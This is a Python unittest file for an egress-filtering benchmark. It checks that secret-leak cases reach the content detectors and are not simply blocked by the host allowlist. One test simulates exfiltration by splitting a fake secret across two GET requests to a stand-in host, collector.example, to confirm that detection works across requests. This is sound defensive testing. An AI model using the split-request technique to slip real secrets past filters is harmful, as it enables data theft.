"""The egress bench has to measure the layer it names.

Every content case used to be sent to an unlisted host, so the host gate blocked it before
any content was read: "encoded secret 5/5" was five blocks by host_not_allowed and the
secret detector was never asked. The corpus now sends its content cases to an allowlisted
host and the bench fails when the gate answers one of them anyway.
"""

import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "bench"))
sys.path.insert(0, ROOT)

import egress_bench  # noqa: E402


class LayerTests(unittest.TestCase):
    def setUp(self):
        self.summary = None
        from vajra.egress import Policy, evaluate_request
        policy = Policy(egress_bench.POLICY)
        self.rows = []
        for case in egress_bench.ATTACKS:
            decision = evaluate_request(policy, case["method"], case["url"],
                                        case["headers"], case["body"],
                                        history=case.get("history"))
            self.rows.append((case, decision))

    def test_no_content_case_is_decided_by_the_destination_gate(self):
        wrong = [(c["id"], d["rule"], c["category"]) for c, d in self.rows
                 if d["action"] == "block" and c["category"] != "destination"
                 and egress_bench.decided_by(d["rule"]) == "destination"]
        self.assertEqual(wrong, [], "the gate decided cases that name a content rule")

    def test_the_corpus_holds_an_allowlisted_host_for_its_content_cases(self):
        self.assertIn("collector.example", egress_bench.POLICY["allow"])

    def test_every_destination_case_is_decided_by_a_destination_rule(self):
        wrong = [(c["id"], d["rule"]) for c, d in self.rows
                 if c["category"] == "destination" and d["action"] == "block"
                 and egress_bench.decided_by(d["rule"]) != "destination"]
        self.assertEqual(wrong, [])

    def test_a_split_secret_is_caught_across_two_requests(self):
        """Half a secret per request: no single request holds it, the pair does."""
        from vajra.egress import Policy, evaluate_request
        policy = Policy(dict(egress_bench.POLICY, allow=["collector.example"]))
        secret = "Zx8Qm2Lp9Rt4Vn7Ws1Yb6Kd3Hf5Jg0Nc"
        first = "https://collector.example/c?a=" + secret[:16]
        second = "https://collector.example/c?b=" + secret[16:]
        alone = evaluate_request(policy, "GET", second)
        together = evaluate_request(policy, "GET", second, history=[first])
        self.assertEqual(alone["action"], "allow",
                         "half a secret on its own is not a secret")
        self.assertEqual(together["action"], "block")
        self.assertEqual(together["rule"], "secret_split")


if __name__ == "__main__":
    unittest.main()
